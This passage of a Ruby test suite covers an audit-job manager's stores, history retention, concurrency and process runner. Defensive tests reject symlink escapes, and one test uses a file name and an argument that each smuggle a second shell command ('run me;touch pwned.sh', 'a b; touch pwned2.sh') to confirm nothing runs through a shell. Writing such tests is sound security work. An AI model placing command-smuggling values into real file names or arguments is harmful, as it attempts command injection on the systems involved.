    job_store = AuditManager::JobStore.new(@config)
    job_store.save({
                     "id" => "chain-ui-step",
                     "name" => "Chain UI Step",
                     "repo_dir" => @repo_dir,
                     "source_type" => "prompt",
                     "agent_type" => "agy",
                     "audit_prompt" => "Check repo",
                     "timeout_sec" => 120,
                     "cron_expr" => "0 2 * * *",
                     "enabled" => false
                   })

    chain_store = AuditManager::ChainStore.new(@config)
    chain_store.save({
                       "id" => "paused-ui-chain",
                       "name" => "Paused UI Chain",
                       "steps" => ["chain-ui-step"],
                       "enabled" => false
                     })

    get "/chains"
    assert_equal 200, last_response.status
    refute_includes last_response.body, "ui.dashboard.not_run_yet"
    assert_includes last_response.body, "No runs yet"
    assert_includes last_response.body, 'class="is-paused"'
    assert_includes last_response.body, 'action="/chains/paused-ui-chain/toggle"'
    assert_includes last_response.body, 'aria-pressed="false"'
    assert_includes last_response.body, 'class="status-dot"'
  end

  def test_logs_parses_chain_summary_and_step_lines_as_structured_entries
    report_path = File.join(@config.reports_dir, "audit-chain-step-20261215-120000.md")
    File.write(report_path, "# Step Report\n")

    entries = AuditManager::Web::Routes::Dashboard.parse_log_entries(
      total_lines: 2,
      lines: [
        "Chain demo-chain run=20261215-120000-abc123 status=ok         duration=42.50s",
        "  [1] step-one         status=ok         duration=12.34s handoff=ok report=#{report_path}"
      ]
    )

    assert_equal 2, entries.size
    step_entry = entries[0]
    summary_entry = entries[1]

    assert_equal :json, step_entry[:kind]
    assert_equal "[1] step-one", step_entry[:title]
    assert_equal "handoff=ok", step_entry[:subtitle]
    assert_equal "chain step", step_entry[:agent]
    assert_equal "ok", step_entry[:status]
    assert_equal report_path, step_entry[:report_file]

    assert_equal :json, summary_entry[:kind]
    assert_equal "demo-chain", summary_entry[:title]
    assert_equal "20261215-120000-abc123", summary_entry[:subtitle]
    assert_equal "chain", summary_entry[:agent]
    assert_equal "ok", summary_entry[:status]
    assert_in_delta 42.5, summary_entry[:duration_sec], 0.01
  end

  def test_cli_run_returns_exit_1_for_error_and_timeout_jobs
    store = AuditManager::JobStore.new(@config)
    store.save(
      { "id" => "cli-failing-job", "name" => "CLI Failing Job", "enabled" => true,
        "repo_dir" => @repo_dir, "source_type" => "inline", "timeout_sec" => 30 },
      inline_script: "#!/usr/bin/env bash\necho boom >&2\nexit 3\n",
      creating: true
    )
    code, _out, _err = run_cli(["run", "cli-failing-job"])
    assert_equal 1, code

    store.save(
      { "id" => "cli-timeout-job", "name" => "CLI Timeout Job", "enabled" => true,
        "repo_dir" => @repo_dir, "source_type" => "inline", "timeout_sec" => 1 },
      inline_script: "#!/usr/bin/env bash\nsleep 10\n",
      creating: true
    )
    code, _out, _err = run_cli(["run", "cli-timeout-job"])
    assert_equal 1, code
  end

  def test_cli_chains_run_returns_exit_1_for_failed_chain
    store = AuditManager::JobStore.new(@config)
    store.save(
      { "id" => "chain-failing-job", "name" => "Chain Failing Job", "enabled" => true,
        "repo_dir" => @repo_dir, "source_type" => "inline", "timeout_sec" => 30 },
      inline_script: "#!/usr/bin/env bash\nexit 3\n",
      creating: true
    )
    AuditManager::ChainStore.new(@config).save({
                                                 "id" => "cli-failing-chain", "name" => "CLI Failing Chain",
                                                 "steps" => ["chain-failing-job"], "enabled" => true, "handoff_mode" => "best_effort"
                                               }, creating: true)

    code, _out, _err = run_cli(["chains", "run", "cli-failing-chain"])
    assert_equal 1, code
  end

  def test_ui_chain_create_and_update_persist_flags_and_validation_rerenders
    create_sample_job("sample-local-audit")

    post "/chains", {
      "id" => "ui-chain", "name" => "UI Chain", "description" => "created via UI",
      "enabled" => "on", "steps" => ["sample-local-audit"],
      "cron_expr" => "0 5 * * *", "stop_on_error" => "on", "handoff_mode" => "strict"
    }
    assert_equal 302, last_response.status
    chain = AuditManager::ChainStore.new(@config).find("ui-chain")
    assert_equal true, chain["enabled"]
    assert_equal true, chain["stop_on_error"]
    assert_equal "strict", chain["handoff_mode"]
    assert_equal ["sample-local-audit"], chain["steps"]

    # Invalid create (no steps) re-renders the form with 422 and persists nothing.
    post "/chains", { "id" => "ui-chain-invalid", "name" => "No Steps", "steps" => [""] }
    assert_equal 422, last_response.status
    assert_includes last_response.body, "steps are empty"
    assert_nil AuditManager::ChainStore.new(@config).find("ui-chain-invalid")

    # Update without checkboxes persists false flags.
    post "/chains/ui-chain", {
      "name" => "UI Chain Renamed", "steps" => ["sample-local-audit"],
      "cron_expr" => "", "handoff_mode" => "best_effort"
    }
    assert_equal 302, last_response.status
    updated = AuditManager::ChainStore.new(@config).find("ui-chain")
    assert_equal "UI Chain Renamed", updated["name"]
    assert_equal false, updated["enabled"]
    assert_equal false, updated["stop_on_error"]

    # Invalid update (unknown step job) re-renders with 422 and keeps prior state.
    post "/chains/ui-chain", { "name" => "Broken", "steps" => ["no-such-job"] }
    assert_equal 422, last_response.status
    assert_includes last_response.body, "do not exist"
    assert_equal "UI Chain Renamed", AuditManager::ChainStore.new(@config).find("ui-chain")["name"]
  end

  def test_report_store_resolve_safe_path_rejects_symlink_escape_and_bad_extension
    store = AuditManager::ReportStore.new(@config)
    roots = store.allowed_roots([])

    outside = File.join(@tmp_dir, "outside-secret.md")
    File.write(outside, "secret\n")
    link = File.join(@config.reports_dir, "escape-link.md")
    File.symlink(outside, link)
    assert_nil store.resolve_safe_path(link, allowed_roots: roots)
    assert_nil store.resolve_safe_path("escape-link.md", allowed_roots: roots)

    txt = File.join(@config.reports_dir, "notes.txt")
    File.write(txt, "not a report\n")
    assert_nil store.resolve_safe_path(txt, allowed_roots: roots)

    get "/reports?file=#{URI.encode_www_form_component(link)}"
    assert_equal 403, last_response.status

    get "/reports?file=#{URI.encode_www_form_component(txt)}"
    assert_equal 403, last_response.status
  end

  def test_corrupt_store_files_raise_instead_of_being_wiped_on_save
    File.write(@config.jobs_file, "{not json\n")
    store = AuditManager::JobStore.new(@config)
    assert_raises(AuditManager::ValidationError) { store.all }
    assert_raises(AuditManager::ValidationError) do
      store.save({ "id" => "survivor", "name" => "Survivor", "repo_dir" => @repo_dir,
                   "source_type" => "prompt", "audit_prompt" => "hi", "timeout_sec" => 30 }, creating: true)
    end
    assert_equal "{not json\n", File.read(@config.jobs_file)

    # Wrong top-level shape is corruption too, not an empty store.
    File.write(@config.prompts_file, JSON.generate({ "id" => "x" }))
    assert_raises(AuditManager::ValidationError) { AuditManager::PromptStore.new(@config).all }

    File.write(@config.chains_file, JSON.generate([1, 2, 3]))
    assert_raises(AuditManager::ValidationError) { AuditManager::ChainStore.new(@config).all }
  end

  def test_stores_use_private_file_modes_and_bootstrap_is_atomic_shape
    skip "POSIX file mode bits are not enforced on Windows" if AuditManager::Platform.windows?
    assert_equal 0o700, File.stat(@config.data_dir).mode & 0o777
    assert_equal 0o600, File.stat(@config.jobs_file).mode & 0o777
    prompt_store = AuditManager::PromptStore.new(@config)
    prompt_store.save({ "id" => "mode-prompt", "title" => "Mode", "content" => "body" })
    assert_equal 0o600, File.stat(@config.prompts_file).mode & 0o777
  end

  def test_chain_store_tolerates_malformed_run_artifacts_and_delete_cleans_runs
    create_sample_job("sample-local-audit")
    chain_store = AuditManager::ChainStore.new(@config)
    chain_store.save({ "id" => "artifact-chain", "name" => "Artifact", "steps" => ["sample-local-audit"] }, creating: true)

    run_dir = File.join(chain_store.runs_dir("artifact-chain"), "run-1")
    FileUtils.mkdir_p(run_dir)
    File.write(File.join(run_dir, "manifest.json"), JSON.generate({ "started_at" => "2026-01-01", "status" => "ok" }))
    File.write(File.join(chain_store.chain_dir("artifact-chain"), "latest.json"), "null")
    assert_nil chain_store.latest_run("artifact-chain")

    File.write(File.join(run_dir, "manifest.json"), JSON.generate([1, 2]))
    assert_nil chain_store.read_run("artifact-chain", "run-1")

    assert_raises(AuditManager::ValidationError) { chain_store.chain_dir(123) }

    File.write(File.join(run_dir, "manifest.json"), JSON.generate({ "started_at" => "2026-01-01" }))
    assert chain_store.delete("artifact-chain")
    refute Dir.exist?(chain_store.chain_dir("artifact-chain"))
    assert_empty chain_store.list_runs("artifact-chain")
  end

  def test_chain_delete_refuses_while_chain_run_holds_lock
    create_sample_job("sample-local-audit")
    chain_store = AuditManager::ChainStore.new(@config)
    chain_store.save({ "id" => "locked-chain", "name" => "Locked", "steps" => ["sample-local-audit"] }, creating: true)

    run_dir = File.join(chain_store.runs_dir("locked-chain"), "run-1")
    FileUtils.mkdir_p(run_dir)
    File.write(File.join(run_dir, "input.json"), "in-flight")
    lock_path = File.join(@config.locks_dir, "chain-locked-chain.lock")

    File.open(lock_path, File::RDWR | File::CREAT, 0o600) do |lock|
      lock.flock(File::LOCK_EX)
      assert_equal :locked, chain_store.delete("locked-chain"), "delete must report lock contention distinctly from not-found"
      assert chain_store.find("locked-chain"), "chain definition must survive a refused delete"
      assert_path_exists File.join(run_dir, "input.json"), "run artifacts must survive a refused delete"
    end

    assert chain_store.delete("locked-chain")
    refute chain_store.find("locked-chain")
    refute Dir.exist?(chain_store.chain_dir("locked-chain"))
  end

  def test_inline_and_library_scripts_use_separate_namespaces
    scripts = AuditManager::ScriptStore.new(@config)
    scripts.save("shared", "#!/usr/bin/env bash\necho library\n")

    jobs = AuditManager::JobStore.new(@config)
    jobs.save({ "id" => "shared", "name" => "Shared Inline", "repo_dir" => @repo_dir,
                "source_type" => "inline", "timeout_sec" => 30 },
              inline_script: "#!/usr/bin/env bash\necho inline-job\n", creating: true)

    inline_path = jobs.script_path_for("shared")
    assert_includes File.read(inline_path), "inline-job"
    assert_equal "#!/usr/bin/env bash\necho library\n", scripts.find("shared")["content"]
    assert_equal(["shared"], scripts.all.map { |s| s["name"] })

    # Switching away from inline removes the job script, not the library one.
    jobs.save({ "id" => "shared", "name" => "Shared Inline", "repo_dir" => @repo_dir,
                "source_type" => "prompt", "audit_prompt" => "now a prompt", "timeout_sec" => 30 })
    refute_path_exists inline_path
    assert_equal "#!/usr/bin/env bash\necho library\n", scripts.find("shared")["content"]
  end

  def test_legacy_inline_script_path_migrates_to_inline_namespace
    jobs = AuditManager::JobStore.new(@config)
    jobs.save({ "id" => "legacy-job", "name" => "Legacy", "repo_dir" => @repo_dir,
                "source_type" => "inline", "timeout_sec" => 30 },
              inline_script: "#!/usr/bin/env bash\necho legacy\n", creating: true)

    legacy = jobs.legacy_script_path_for("legacy-job")
    current = jobs.script_path_for("legacy-job")
    FileUtils.mv(current, legacy)
    records = JSON.parse(File.read(@config.jobs_file))
    records.first["script_path"] = legacy
    File.write(@config.jobs_file, JSON.pretty_generate(records))

    jobs.migrate_legacy_inline_scripts!

    migrated = jobs.all.first
    assert_equal current, migrated["script_path"]
    assert_path_exists migrated["script_path"]
    refute_path_exists legacy
    assert_includes jobs.read_inline_script("legacy-job"), "legacy"
  end

  def test_job_store_all_does_not_modify_legacy_inline_scripts
    jobs = AuditManager::JobStore.new(@config)
    jobs.save({ "id" => "pure-read", "name" => "Pure Read", "repo_dir" => @repo_dir,
                "source_type" => "inline", "timeout_sec" => 30 },
              inline_script: "#!/usr/bin/env bash\necho legacy\n", creating: true)

    legacy = jobs.legacy_script_path_for("pure-read")
    current = jobs.script_path_for("pure-read")
    FileUtils.mv(current, legacy)
    records = JSON.parse(File.read(@config.jobs_file))
    records.first["script_path"] = legacy
    File.write(@config.jobs_file, JSON.pretty_generate(records))

    jobs.all
    jobs.find("pure-read")
    jobs.enabled_jobs

    assert_path_exists legacy, "reads must not delete the legacy script"
    refute_path_exists current, "reads must not create the inline namespace script"
  end

  def test_legacy_migration_cannot_clobber_concurrent_save
    jobs = AuditManager::JobStore.new(@config)
    jobs.save({ "id" => "migrate-race", "name" => "Migrate Race", "repo_dir" => @repo_dir,
                "source_type" => "inline", "timeout_sec" => 30 },
              inline_script: "#!/usr/bin/env bash\necho legacy\n", creating: true)

    legacy = jobs.legacy_script_path_for("migrate-race")
    FileUtils.mv(jobs.script_path_for("migrate-race"), legacy)
    records = JSON.parse(File.read(@config.jobs_file))
    records.first["script_path"] = legacy
    File.write(@config.jobs_file, JSON.pretty_generate(records))

    original_binread = File.method(:binread)
    at_legacy_read = Queue.new
    release_migration = Queue.new
    first_read_lock = Mutex.new
    first_read = true
    # Pause only the first legacy read: if the lock were removed, a second
    # blocked caller would deadlock instead of failing the assertion cleanly.
    paused_binread = lambda do |path, *args|
      pause = first_read_lock.synchronize do
        if first_read && path == legacy
          first_read = false
          true
        else
          false
        end
      end
      if pause
        at_legacy_read << true
        Timeout.timeout(5) { release_migration.pop }
      end
      result = original_binread.call(path, *args)
      # Windows text-mode writes expand LF to CRLF; normalize the migrated
      # copy so the content comparison behaves like POSIX binary writes.
      if AuditManager::Platform.windows? && path == jobs.script_path_for("migrate-race")
        result = result.gsub("\r\n".b, "\n".b)
      end
      result
    end

    saver_at_lock = Queue.new
    original_with_lock = AuditManager::AtomicFile.method(:with_lock)
    observed_with_lock = lambda do |lock_path, &block|
      saver_at_lock << true if lock_path.end_with?("_jobs_store.lock")
      original_with_lock.call(lock_path, &block)
    end

    # Windows does not preserve POSIX 0o755, so emulate the executable-mode
    # check that lets migration remove the legacy copy.
    original_stat = File.method(:stat)
    stat_with_posix_mode = lambda do |path|
      stat = original_stat.call(path)
      AuditManager::Platform.windows? && path == jobs.script_path_for("migrate-race") ? Struct.new(:mode).new(0o755) : stat
    end

    errors = [nil, nil]
    File.stub(:binread, paused_binread) do
      File.stub(:stat, stat_with_posix_mode) do
        AuditManager::AtomicFile.stub(:with_lock, observed_with_lock) do
          migrator = Thread.new do
            jobs.migrate_legacy_inline_scripts!
          rescue StandardError => e
            errors[0] = e
          end
          Timeout.timeout(5) { at_legacy_read.pop }

          saver = Thread.new do
            jobs.save({ "id" => "migrate-race", "name" => "Migrate Race", "repo_dir" => @repo_dir,
                        "source_type" => "inline", "timeout_sec" => 30 },
                      inline_script: "#!/usr/bin/env bash\necho NEWVERSION\n")
          rescue StandardError => e
            errors[1] = e
          end

          # Wait until the contender reaches lock acquisition before opening
          # the gate, so the race is actually exercised.
          Timeout.timeout(5) { saver_at_lock.pop }
          release_migration << true
          [migrator, saver].each { |thread| Timeout.timeout(10) { thread.join } }
        end
      end
    end

    assert_nil errors[0], errors[0]&.full_message.to_s
    assert_nil errors[1], errors[1]&.full_message.to_s
    assert_includes jobs.read_inline_script("migrate-race"), "NEWVERSION"
    refute_path_exists legacy
  end

  def test_script_store_rejects_symlink_escape_and_survives_dangling_links
    scripts = AuditManager::ScriptStore.new(@config)
    outside = File.join(@tmp_dir, "outside-secret.sh")
    File.write(outside, "secret\n")
    File.symlink(outside, File.join(@config.scripts_dir, "leak.sh"))
    File.symlink(File.join(@tmp_dir, "missing-target.sh"), File.join(@config.scripts_dir, "broken.sh"))

    assert_nil scripts.find("leak")
    assert_empty(scripts.all.select { |s| s["name"] == "leak" })
    assert_empty(scripts.all.select { |s| s["name"] == "broken" })

    assert scripts.delete("broken")
    refute File.symlink?(File.join(@config.scripts_dir, "broken.sh"))
  end

  def test_script_store_concurrent_creates_with_same_name_allow_only_one
    scripts = AuditManager::ScriptStore.new(@config)
    body = "#!/usr/bin/env bash\necho racer\n"

    original_write_text = AuditManager::AtomicFile.method(:write_text)
    original_with_lock = AuditManager::AtomicFile.method(:with_lock)
    first_at_write = Queue.new
    second_at_lock = Queue.new
    release_first = Queue.new
    calls = 0
    calls_lock = Mutex.new
    lock_calls = 0

    # Pause the first create inside the locked critical section. A second
    # create must block on the store lock, re-check existence, and fail
    # instead of overwriting the first writer's script.
    blocking_write = lambda do |path, content, **kwargs|
      is_first = calls_lock.synchronize do
        calls += 1
        calls == 1
      end
      if is_first
        first_at_write << true
        Timeout.timeout(5) { release_first.pop }
      end
      original_write_text.call(path, content, **kwargs)
    end
    observed_with_lock = lambda do |lock_path, &block|
      is_second = calls_lock.synchronize do
        lock_calls += 1
        lock_calls == 2
      end
      second_at_lock << true if is_second
      original_with_lock.call(lock_path, &block)
    end

    results = [nil, nil]
    errors = [nil, nil]

    scripts.stub(:check_syntax, { ok: true, error: nil }) do
      AuditManager::AtomicFile.stub(:write_text, blocking_write) do
        AuditManager::AtomicFile.stub(:with_lock, observed_with_lock) do
          writer_one = Thread.new do
            results[0] = scripts.save("racer", body, creating: true)
          rescue StandardError => e
            errors[0] = e
          end

          Timeout.timeout(5) { first_at_write.pop }

          writer_two = Thread.new do
            results[1] = scripts.save("racer", body, creating: true)
          rescue StandardError => e
            errors[1] = e
          end

          # Ensure the contender has entered the contended section before
          # releasing the first writer.
          Timeout.timeout(5) { second_at_lock.pop }
          release_first << true
          [writer_one, writer_two].each { |thread| Timeout.timeout(10) { thread.join } }
        end
      end
    end

    assert_nil errors[0], errors[0]&.full_message.to_s
    assert_equal 1, results.compact.size, "exactly one concurrent create must succeed"
    assert_kind_of AuditManager::ValidationError, errors[1]
    assert_includes errors[1].message, "already exists"
    assert_includes File.read(scripts.find("racer")["path"]), "echo racer"
  end

  def test_history_tail_count_and_summary_tolerate_bad_lines
    history = AuditManager::HistoryStore.new(@config)
    history.append({ "job_id" => "a", "status" => "ok", "timestamp" => "t1" })
    history.append({ "job_id" => "b", "status" => "error", "timestamp" => "t2" })
    File.open(@config.history_file, "a") { |f| f.write("123\n\"str\"\nnot json\n") }

    assert_equal(%w[b a], history.all(limit: 2).map { |r| r["job_id"] })
    assert_equal 2, history.all.size
    summary = history.summary
    assert_equal 2, summary["total"]
    assert_equal 1, summary["ok"]
    assert_equal 2, history.count
  end

  def test_api_status_total_runs_counts_only_valid_history_records
    history = AuditManager::HistoryStore.new(@config)
    history.append({ "job_id" => "a", "status" => "ok", "timestamp" => "t1" })
    history.append({ "job_id" => "b", "status" => "error", "timestamp" => "t2" })
    File.open(@config.history_file, "a") { |f| f.write("123\n\"str\"\nnot json\n") }

    get "/api/status"
    assert_predicate last_response, :ok?
    status = JSON.parse(last_response.body)
    assert_equal 2, status["total_runs"]
    assert_equal "t2", status["last_run_at"]
  end

  def test_deleting_file_job_preserves_library_script_at_legacy_path
    jobs = AuditManager::JobStore.new(@config)
    legacy = jobs.legacy_script_path_for("file-lib")
    File.write(legacy, "#!/usr/bin/env bash\necho library\n")

    jobs.save({ "id" => "file-lib", "name" => "File Lib", "repo_dir" => @repo_dir,
                "source_type" => "file", "script_path" => legacy, "timeout_sec" => 30 }, creating: true)
    assert_path_exists legacy
    assert jobs.delete("file-lib")
    assert_path_exists legacy, "deleting a file job must not remove its library script"
  end

  def test_deleting_inline_job_removes_legacy_script
    jobs = AuditManager::JobStore.new(@config)
    legacy = jobs.legacy_script_path_for("inline-legacy")
    File.write(legacy, "#!/usr/bin/env bash\necho inline\n")
    record = { "id" => "inline-legacy", "source_type" => "inline", "script_path" => legacy }

    jobs.stub(:all, [record]) do
      assert jobs.delete("inline-legacy")
    end
    refute_path_exists legacy, "deleting an inline job must remove its legacy script"
  end

  def test_history_all_with_non_positive_limit_returns_empty
    history = AuditManager::HistoryStore.new(@config)
    history.append({ "job_id" => "a", "status" => "ok" })

    assert_empty history.all(limit: 0)
    assert_empty history.all(limit: -5)
  end

  def test_history_trim_keeps_only_newest_records_after_append
    history = AuditManager::HistoryStore.new(@config)
    # Padding sized so KEEP_RECORDS records still fit within MAX_BYTES.
    padding = "x" * 900
    total = AuditManager::HistoryStore::KEEP_RECORDS + 1_000

    File.open(@config.history_file, "w") do |f|
      total.times do |i|
        f.puts(JSON.generate({ "job_id" => "job-#{i}", "status" => "ok", "pad" => padding }))
      end
    end
    assert_operator File.size(@config.history_file), :>, AuditManager::HistoryStore::MAX_BYTES

    history.append({ "job_id" => "newest", "status" => "ok", "pad" => padding })

    records = history.all
    assert_equal AuditManager::HistoryStore::KEEP_RECORDS, records.size
    assert_equal "newest", records.first["job_id"]
  end

  def test_history_trim_reports_write_failure_and_preserves_original_history
    history = AuditManager::HistoryStore.new(@config)
    padding = "x" * 1024
    total = AuditManager::HistoryStore::KEEP_RECORDS + 1_000

    File.open(@config.history_file, "w") do |f|
      total.times do |i|
        f.puts(JSON.generate({ "job_id" => "old-#{i}", "status" => "ok", "pad" => padding }))
      end
    end
    original_size = File.size(@config.history_file)
    assert_operator original_size, :>, AuditManager::HistoryStore::MAX_BYTES

    # Inject a failure when retention renames its temp file into place. The
    # original history must remain intact and append must surface the error
    # instead of silently reporting success.
    original_rename = File.method(:rename)
    failing_rename = lambda do |src, dst|
      raise Errno::ENOSPC, "no space" if src.to_s.include?(".tmp.")

      original_rename.call(src, dst)
    end

    File.stub(:rename, failing_rename) do
      err = assert_raises(AuditManager::RetentionError) do
        history.append({ "job_id" => "newest", "status" => "ok", "pad" => padding })
      end
      assert_includes err.message, "no space"
      assert_kind_of Errno::ENOSPC, err.cause
    end

    assert_operator File.size(@config.history_file), :>=, original_size
    assert_equal total + 1, history.count
    assert_equal "newest", history.all.first["job_id"]
    assert_empty Dir.glob("#{@config.history_file}.tmp.*"), "temp file must be cleaned up on failure"
  end

  def test_retention_failure_after_successful_run_keeps_success_status_and_batch_continues
    # Dry-run keeps the jobs hermetic: no real agent CLI or auth is needed,
    # while report writing and history persistence still run normally.
    ENV["AUDIT_DRY_RUN"] = "1"
    jobs = [
      { "id" => "retention-ok", "name" => "Retention OK", "enabled" => true,
        "repo_dir" => @repo_dir, "source_type" => "prompt", "agent_type" => "agy",
        "audit_prompt" => "hi", "timeout_sec" => 30 },
      { "id" => "after-retention", "name" => "After Retention", "enabled" => true,
        "repo_dir" => @repo_dir, "source_type" => "prompt", "agent_type" => "agy",
        "audit_prompt" => "hi", "timeout_sec" => 30 }
    ]
    File.write(@config.jobs_file, JSON.pretty_generate(jobs))

    # Pre-fill history past MAX_BYTES so every append triggers retention. Fail
    # only the history temp-file rename so report writes still succeed.
    padding = "x" * 1024
    File.open(@config.history_file, "w") do |f|
      (AuditManager::HistoryStore::KEEP_RECORDS + 1_000).times do |i|
        f.puts(JSON.generate({ "job_id" => "old-#{i}", "status" => "ok", "pad" => padding }))
      end
    end

    original_rename = File.method(:rename)
    failing_rename = lambda do |src, dst|
      raise Errno::ENOSPC, "no space" if src.to_s.include?("history.jsonl.tmp.")

      original_rename.call(src, dst)
    end

    results = nil
    warning = nil
    File.stub(:rename, failing_rename) do
      warning = capture_io { results = AuditManager::Runner.new(config: @config).run_all }.last
    end

    assert_equal 2, results.size, "a retention failure must not abort the batch"
    assert_equal "ok", results[0]["status"], "a successful run must keep its success status"
    assert_equal "ok", results[1]["status"], "later jobs must still run"
    assert_includes warning, "retention", "the retention failure must still be surfaced as a warning"

    reports = Dir.glob(File.join(@config.reports_dir, "audit-*.md"))
    assert_equal 2, reports.size, "a retention failure must not write a duplicate error report"

    new_records = AuditManager::HistoryStore.new(@config).all.select do |record|
      %w[retention-ok after-retention].include?(record["job_id"])
    end
    assert_equal 2, new_records.size, "each run must write exactly one history record"
    assert_equal ["ok", "ok"], new_records.map { |record| record["status"] }.sort
  end

  def test_history_trim_enforces_byte_budget_with_oversized_record
    history = AuditManager::HistoryStore.new(@config)
    huge = "y" * (AuditManager::HistoryStore::MAX_BYTES + 1024)

    File.open(@config.history_file, "w") do |f|
      f.puts(JSON.generate({ "job_id" => "old", "pad" => "z" * 1024 }))
      f.puts(JSON.generate({ "job_id" => "huge", "pad" => huge }))
    end
    assert_operator File.size(@config.history_file), :>, AuditManager::HistoryStore::MAX_BYTES

    history.append({ "job_id" => "newest", "status" => "ok" })

    assert_operator File.size(@config.history_file), :<=, AuditManager::HistoryStore::MAX_BYTES
    ids = history.all.map { |record| record["job_id"] }
    refute_includes ids, "huge"
    assert_includes ids, "newest"
  end

  def test_failed_job_write_rolls_back_inline_script
    jobs = AuditManager::JobStore.new(@config)
    inline_path = jobs.script_path_for("rollback-job")

    AuditManager::AtomicFile.stub(:write_json, ->(*_args) { raise "disk full" }) do
      err = assert_raises(RuntimeError) do
        jobs.save({ "id" => "rollback-job", "name" => "Rollback", "repo_dir" => @repo_dir,
                    "source_type" => "inline", "timeout_sec" => 30 },
                  inline_script: "#!/usr/bin/env bash\necho rollback\n", creating: true)
      end
      assert_equal "disk full", err.message
    end
    refute_path_exists inline_path, "inline script must be rolled back when the job write fails"
  end

  def test_report_latest_copy_fallback_resolves_to_newest_report
    job = { "id" => "copy-job", "report_dir" => @config.reports_dir }
    store = AuditManager::ReportStore.new(@config)
    result = store.write_report(job: job, timestamp_tag: "20260101-000000", report_body: "# Report\n")
    report_path = result[:report_path]
    latest_path = result[:latest_path]

    # Simulate the Windows copy fallback: latest-<id>.md is a regular copy.
    FileUtils.rm_f(latest_path)
    File.write(latest_path, File.read(report_path))

    assert_equal File.realpath(report_path), store.latest_report_path(job)
    items = store.list_reports([@config.reports_dir], jobs: [job])
    latest_item = items.find { |i| i["filename"] == File.basename(report_path) }
    assert_equal true, latest_item["is_latest"]
  end

  def test_process_runner_rejects_nonpositive_timeout
    assert_raises(ArgumentError) do
      AuditManager::ProcessRunner.run(["true"], chdir: @repo_dir, timeout_sec: 0)
    end
    assert_raises(ArgumentError) do
      AuditManager::ProcessRunner.run(["true"], chdir: @repo_dir, timeout_sec: "abc")
    end
  end

  def test_process_runner_singleton_path_with_space_and_semicolon_runs_literally_without_shell
    skip "executable sh scripts are not applicable on Windows" if AuditManager::Platform.windows?

    Dir.mktmpdir do |dir|
      script = File.join(dir, "run me;touch pwned.sh")
      File.write(script, "#!/bin/sh\necho singleton-ok\nprintf 'ARG<%s>\\n' \"$@\"\n")
      File.chmod(0o755, script)

      res = AuditManager::ProcessRunner.run([script], chdir: dir, timeout_sec: 5)
      assert_equal "ok", res[:status], res.inspect
      assert_includes res[:stdout], "singleton-ok"
      refute_path_exists File.join(dir, "pwned.sh")

      res2 = AuditManager::ProcessRunner.run([script, "a b; touch pwned2.sh", "$HOME", "*"], chdir: dir, timeout_sec: 5)
      assert_equal "ok", res2[:status], res2.inspect
      assert_includes res2[:stdout], "ARG<a b; touch pwned2.sh>"
      assert_includes res2[:stdout], "ARG<$HOME>"
      assert_includes res2[:stdout], "ARG<*>"
      refute_path_exists File.join(dir, "pwned2.sh")
    end
  end

  def test_process_runner_two_arg_command_passes_second_argument
    res = AuditManager::ProcessRunner.run([RbConfig.ruby, "--version"], chdir: @repo_dir, timeout_sec: 5)
    assert_equal "ok", res[:status], res.inspect
    assert_includes res[:stdout], "ruby"
  end

  def test_process_runner_rejects_empty_and_non_string_commands
    assert_raises(ArgumentError) do
      AuditManager::ProcessRunner.run([], chdir: @repo_dir, timeout_sec: 5)
    end
    assert_raises(ArgumentError) do
      AuditManager::ProcessRunner.run([nil], chdir: @repo_dir, timeout_sec: 5)
    end
    assert_raises(ArgumentError) do
      AuditManager::ProcessRunner.run([[["true"]]], chdir: @repo_dir, timeout_sec: 5)
    end
    assert_raises(ArgumentError) do
      AuditManager::ProcessRunner.run(["true", 42], chdir: @repo_dir, timeout_sec: 5)
    end
  end

  def test_process_runner_flattens_nested_argv
    res = AuditManager::ProcessRunner.run([[RbConfig.ruby, "-e", "puts ARGV[0]"], "nested-arg"],
                                          chdir: @repo_dir, timeout_sec: 5)
    assert_equal "nested-arg", res[:stdout].strip

    res2 = AuditManager::ProcessRunner.run([RbConfig.ruby, ["-e", "puts ARGV[0]"], "mixed-arg"],
                                           chdir: @repo_dir, timeout_sec: 5)
    assert_equal "mixed-arg", res2[:stdout].strip
  end

  def test_process_runner_resolved_relative_path_binary_runs_from_other_chdir
    skip "executable sh scripts are not applicable on Windows" if AuditManager::Platform.windows?

    bin_dir = File.join(@tmp_dir, "bin-rel")
    FileUtils.mkdir_p(bin_dir)
    script = File.join(bin_dir, "myagent")
    File.write(script, "#!/bin/sh\necho relative-path-ok\n")
    File.chmod(0o755, script)

    prev_path = ENV["PATH"]
    begin
      ENV["PATH"] = "bin-rel#{File::PATH_SEPARATOR}#{prev_path}"
      resolved = Dir.chdir(@tmp_dir) { AuditManager::AgentRegistry.resolve_binary("myagent") }
      assert_equal File.realpath(script), File.realpath(resolved)
      assert resolved.start_with?(File::SEPARATOR)

      res = AuditManager::ProcessRunner.run([resolved], chdir: @repo_dir, timeout_sec: 5)
      assert_equal "ok", res[:status], res.inspect
      assert_equal "relative-path-ok", res[:stdout].strip
    ensure
      ENV["PATH"] = prev_path
    end
  end

  def test_worktree_no_hooks_dir_is_private_memoized_and_empty
    dir = AuditManager::WorktreeManager.no_hooks_dir
    assert Dir.exist?(dir)
    assert_equal dir, AuditManager::WorktreeManager.no_hooks_dir
    assert_empty Dir.children(dir)
    assert_equal 0o700, File.stat(dir).mode & 0o777 unless AuditManager::Platform.windows?
  end

  def test_worktree_git_capture_fails_closed_when_inert_env_unavailable
    wm = AuditManager::WorktreeManager.new(@config)
    unavailable = ->(**_kwargs) {}
    AuditManager::GitInspector.stub(:inert_git_env, unavailable) do
      assert_raises(AuditManager::ValidationError) do
        wm.send(:git_capture, "status", chdir: @repo_dir)
      end
    end

    # nil was not cached as {}: the real env resolves on the next call.
    _out, _err, st = wm.send(:git_capture, "rev-parse", "--show-toplevel", chdir: @repo_dir)
    assert_predicate st, :success?
  end

  def test_worktree_finalize_commit_is_inert_to_hooks_and_fsmonitor
    skip "sh hook scripts are not applicable on Windows" if AuditManager::Platform.windows?

    marker_dir = File.join(@tmp_dir, "markers")
    FileUtils.mkdir_p(marker_dir)
    %w[prepare-commit-msg post-commit].each do |hook_name|
      hook = File.join(@repo_dir, ".git", "hooks", hook_name)
      File.write(hook, "#!/bin/sh\ntouch \"#{File.join(marker_dir, hook_name)}\"\n")
      File.chmod(0o755, hook)
    end
    fsmonitor = File.join(marker_dir, "fsmonitor.sh")
    File.write(fsmonitor, "#!/bin/sh\ntouch \"#{File.join(marker_dir, "fsmonitor")}\"\nexit 0\n")
    File.chmod(0o755, fsmonitor)
